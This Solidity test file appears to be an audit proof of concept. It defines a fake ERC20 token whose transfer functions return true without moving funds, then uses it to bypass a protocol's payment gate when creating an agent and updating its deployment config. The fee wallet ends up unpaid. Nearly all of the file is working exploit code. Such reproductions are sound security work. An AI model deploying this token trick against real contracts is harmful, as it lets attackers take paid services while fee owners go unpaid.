// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

// A configured payment token whose transferFrom returns true but performs no
// actual transfer (e.g. paused/blacklisted/no-op token). SafeERC20 only checks
// the boolean return value, so the payment gate is bypassed and the fee wallet
// receives nothing.
contract NoOpToken_9015_L07b1_r3 {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function decimals() external pure returns (uint8) {
        return 18;
    }

    function transferFrom(address, address, uint256) external pure returns (bool) {
        return true;
    }

    function transfer(address, uint256) external pure returns (bool) {
        return true;
    }

    function approve(address, uint256) external pure returns (bool) {
        return true;
    }
}

contract Exploit_9015_L07b1_r3 is ExhibitHarness {
    function _setupPayment(address token) private {
        blueprint.addPaymentAddress(token);
        blueprint.setCreateAgentTokenCost(token, 100e18);
        blueprint.setUpdateCreateAgentTokenCost(token, 50e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        NoOpToken_9015_L07b1_r3 token = new NoOpToken_9015_L07b1_r3();
        _measureToken(address(token));
        _protocol(address(blueprint));

        address attacker = address(0xB0B);
        _attacker(attacker);
        _victim(blueprint.feeCollectionWalletAddress());

        _setupPayment(address(token));

        bytes32 pid = bytes32(uint256(1));
        string memory proposal = "base64Proposal";
        string memory url = "https://example.com";

        // Attacker creates an agent with a non-zero private worker so the
        // request status becomes Pickup (required for config updates).
        vm.prank(attacker);
        bytes32 requestID = blueprint.createAgentWithToken(
            pid, proposal, attacker, url, address(token)
        );

        // Attacker updates the deployment config; the fee is "paid" via the
        // no-op token, so the fee wallet receives nothing. This is the
        // forbidden/unpaid operation that should have been gated by payment.
        bytes memory data = abi.encodeWithSelector(
            blueprint.updateWorkerDeploymentConfig.selector,
            address(token), pid, requestID, "updatedBase64Config"
        );
        bool ok = _bypass("unpaidConfigUpdate", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertEq(
            token.balanceOf(blueprint.feeCollectionWalletAddress()),
            0,
            "fee wallet should remain unpaid"
        );
        assertTrue(requestID != bytes32(0), "agent request should exist");
    }
}
